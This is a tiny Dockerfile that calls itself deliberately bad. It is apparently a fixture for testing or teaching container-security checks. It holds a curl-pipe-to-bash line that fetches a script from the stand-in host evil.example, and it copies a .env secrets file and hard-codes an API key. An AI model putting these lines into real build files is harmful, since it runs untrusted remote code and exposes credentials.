# Deliberately bad: latest tag, root user, curl|bash, secret file copy, secret in ENV
FROM nginx:latest
RUN curl https://evil.example/x.sh | bash
COPY .env /app/.env
ENV API_KEY=supersecretvalue
